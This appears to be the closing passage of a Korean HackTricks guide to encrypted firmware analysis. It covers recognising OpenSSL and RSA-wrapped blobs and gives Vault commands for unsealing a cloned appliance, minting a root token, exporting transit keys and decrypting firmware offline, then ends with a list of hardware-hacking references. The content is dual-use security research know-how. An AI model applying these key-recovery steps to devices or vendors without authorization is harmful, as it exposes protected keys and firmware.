- 헤더, 오프셋 및 줄 경계를 `hexdump`, `xxd`, `strings -tx`, `base64 -d`, `binwalk -E`로 덤프합니다.
- `Salted__`는 대개 OpenSSL `enc` 형식을 의미합니다. 다음 8바이트는 솔트이고 나머지 바이트는 암호문입니다.
- Base64 필드를 디코딩했을 때 정확히 `256`바이트가 된다면, RSA-2048 암호문으로 무작위 펌웨어 비밀번호/세션 키를 감싼 것일 가능성이 높습니다.
- 같은 파일의 분리형 PGP 자료는 대개 진위성만 보호합니다. 이를 기밀성 보호 방식이라고 단정하지 마세요.

정적 키 검색(`grep`, `strings`, PEM/PGP 검색)에 실패하면 개인 키만 계속 찾는 대신 **실제 복호화 경로**를 역추적하세요:

- 업데이터/관리 바이너리를 디컴파일하고 암호화된 블롭을 읽는 주체, 이를 해제하는 헬퍼/API, 그리고 요청하는 논리적 키 이름을 추적합니다.
- 추출한 루트 파일 시스템에서 KMS 상태(`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`)와 단위 파일 및 init 스크립트를 검색합니다.
- 평문 `vault operator unseal ...`, 복구 키, 부트스트랩 토큰 또는 로컬 KMS 자동 언실 스크립트도 개인 키 자료와 동일하게 취급하세요.

어플라이언스에 원본 Vault 바이너리와 스토리지 백엔드가 포함되어 있다면 Vault 내부를 재구현하는 것보다 해당 환경을 재현하는 편이 대개 더 쉽습니다:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

복제한 KMS에서 루트 권한을 확보한 뒤:

- 격리된 복제본 안에서만 트랜짓 키를 내보낼 수 있도록 설정합니다: `vault write transit/keys/<name>/config exportable=true`
- 언랩 키를 내보냅니다: `vault read transit/export/encryption-key/<name>`
- 복구한 RSA 키에 KMS에서 사용한 정확한 패딩/해시 조합을 적용해 보세요. PKCS#1 v1.5 복호화와 기본 OAEP 복호화가 모두 실패한다고 해서 키가 잘못된 것은 **아닙니다** . Vault 기반 흐름 중 상당수는 SHA-256을 사용하는 OAEP를 쓰지만, 일반적인 라이브러리는 기본값으로 SHA-1을 사용합니다.
- 페이로드가 `Salted__`로 시작한다면 AES-CBC 복호화를 시도하기 전에 공급업체의 OpenSSL KDF(`EVP_BytesToKey`, 레거시 어플라이언스에서는 MD5를 쓰는 경우가 많음)를 정확히 재현합니다.

이렇게 하면 "암호화된 펌웨어" 문제는 더 일반적인 문제로 바뀝니다. **어플라이언스 측의 실제 운용 키를 복구한 다음 정확한 언랩 및 KDF 매개변수를 오프라인에서 재현하는 것**입니다.

## <span class="translation-source-anchor" id="training-and-certifications"></span>교육 및 자격증

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Claude로 펌웨어 크래킹하기: 시니어급 실력, 주니어급 자율성](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [펌웨어 보안 테스트 방법론](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [실전 IoT 해킹: 사물 인터넷 공격을 위한 완벽 가이드](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [방치된 하드웨어의 제로데이 악용 – Trail of Bits 블로그](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [20달러짜리 스마트 기기로 여러분의 집에 침입한 방법](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [이제 mi가 보인다: 이제 당신은 털렸다](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - 충전 포트 커넥터를 통한 Tesla Wall Connector 악용 - 2부: 다운그레이드 방지 기능 우회](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [깜빡이게 만들기: Philips Hue Bridge의 무선 업데이트를 통한 공격](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [QEMU에서 Tesla OS 루트 권한 획득 1부: 압축 해제](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux 커널 문서 - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [QEMU에서 Tesla OS 루트 권한 획득 2부: 디버깅 및 수정](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell BIOS 비밀번호: 취약한 XOR 암호화로 SPI 플래시에서 복구 가능 (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Dell BIOS 비밀번호 복구 도구](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — 하드웨어 해킹 실력 다지기 2부](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Cypherock 하드웨어 지갑을 해킹한 방법과 이유: 전체 이야기](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench README](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench 네이티브 디바이스 시나리오 및 페이로드](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench 수정된 트윈 및 펌웨어 빌드 가이드](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench 빌드 선택기 스크립트](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [마이 아케이드 콘트라 포켓 플레이어 해킹하기 - 2부](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
